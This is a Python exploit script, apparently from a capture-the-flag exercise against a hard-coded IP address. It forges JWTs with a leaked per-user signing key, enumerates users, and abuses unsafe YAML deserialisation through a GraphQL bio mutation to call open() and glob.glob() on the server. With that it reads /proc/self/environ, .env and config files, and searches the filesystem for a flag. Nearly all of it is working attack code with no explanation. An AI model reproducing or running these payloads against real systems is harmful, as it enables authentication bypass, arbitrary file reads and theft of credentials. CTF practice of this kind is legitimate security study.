#!/usr/bin/env python3
"""Use YamalBio exploit with glob to find OVERCLOCK flag."""
import requests, base64, hashlib, hmac, json, secrets

TARGET = "http://54.151.159.120:8000"
s = requests.Session()

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()
def b64url_json(data: dict) -> str:
    return b64url(json.dumps(data, separators=(",", ":")).encode())
def forge_jwt(user: dict) -> str:
    header = {"alg": "HS256", "typ": "JWT"}
    payload = {"user_id": user["id"], "name": user["name"], "sign_key": user["sign_key"]}
    si = f"{b64url_json(header)}.{b64url_json(payload)}"
    sig = hmac.new(user["sign_key"].encode(), si.encode(), hashlib.sha256).digest()
    return si + "." + b64url(sig)

# Setup
uname = "p" + secrets.token_hex(4)
pw = "P" + secrets.token_hex(8)
r = s.post(f"{TARGET}/api/signup", json={"name": uname, "password": pw}, timeout=10)
r = s.post(f"{TARGET}/api/login", json={"name": uname, "password": pw}, timeout=10)
token = r.json()["token"]
headers = {"Authorization": f"Bearer {token}"}

for uid in range(1, 10):
    r = s.get(f"{TARGET}/api/users/{uid}", headers=headers, timeout=10)
    if not r.ok: break
    u = r.json()
    if u.get("can_edit_yaml_bio"):
        scout = u; break

forged = forge_jwt(scout)
fh = {"Authorization": f"Bearer {forged}", "Content-Type": "application/json"}

def exploit(yaml_str):
    """Submit, commit, and read playerBio. Returns (commit_result, playerBio_personalInfo)."""
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": 'mutation S($p: String!) { submitBio(payload: $p) { id status message } }',
              "variables": {"p": yaml_str}}, timeout=15)
    sid = r.json()["data"]["submitBio"]["id"]
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": f'mutation {{ commitBio(submissionId: {sid}) {{ status message }} }}'}, timeout=15)
    cr = r.json()
    r = s.post(f"{TARGET}/graphql", headers=fh,
        json={"query": "{ playerBio { personalInfo } }"}, timeout=15)
    pi = r.json().get("data", {}).get("playerBio", {}).get("personalInfo", {})
    return cr, pi

def read_file_line(path):
    """Read first line of a file."""
    yaml = f"data: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:builtins.open> ['{path}', r]]"
    cr, pi = exploit(yaml)
    status = cr.get("data", {}).get("commitBio", {}).get("status", "")
    if status == "committed":
        return pi.get("data", "")
    return None

def glob_list(pattern):
    """Glob files matching pattern."""
    yaml = f"files: !<tag:yaml.org,2002:python/object/apply:builtins.next> [!<tag:yaml.org,2002:python/object/apply:glob.glob> ['{pattern}']]"
    cr, pi = exploit(yaml)
    status = cr.get("data", {}).get("commitBio", {}).get("status", "")
    if status == "committed":
        result = pi.get("files", "")
        if result and isinstance(result, str):
            return result  # glob returns list as string representation
        return str(result)
    return None

# 1. Read the full flag file (all lines using multiple reads with Path)
# Let's read /F L A G .md first
print("=== /F L A G .md (all content) ===")
content = read_file_line("/F L A G .md")
print(f"Line 1: {content}")

# 2. Glob for flag files 
print("\n=== SEARCHING FOR FLAG FILES ===")
for pattern in ["/flag*", "/*flag*", "/*.txt", "/F*", "/app/*flag*", "/app/*.txt", "/app/*.md"]:
    result = glob_list(pattern)
    if result:
        print(f"  {pattern}: {result}")

# 3. Read cmdline (first line since null-separated)
print("\n=== CMDLINE ===")
cmd = read_file_line("/proc/self/cmdline")
print(f"  {cmd!r}")

# 4. Read /etc/hostname
print("\n=== HOSTNAME ===")
hn = read_file_line("/etc/hostname")
print(f"  {hn}")

# 5. Read /proc/self/environ (first chunk)
print("\n=== ENVIRON ===")
env = read_file_line("/proc/self/environ")
print(f"  {env!r}"[:500])

# 6. Try to read OVERCLOCK config files
print("\n=== OVERCLOCK CONFIG ===")
for path in ["/app/Caddyfile", "/app/config.yaml", "/app/.env", 
             "/app/docker-compose.yml", "/app/Dockerfile",
             "/app/go.mod", "/app/main.go", "/app/cmd/main.go"]:
    result = read_file_line(path)
    if result:
        print(f"  {path}: {result[:200]}")

# 7. More aggressive flag search with glob
print("\n=== AGGRESSIVE GLOB ===")
for pattern in ["/**/flag*", "/**/.flag*", "/*.md", "/app/**/*.go", "/app/**/*.yaml"]:
    result = glob_list(pattern)
    if result:
        print(f"  {pattern}: {result[:300]}")

print("\n=== DONE ===")
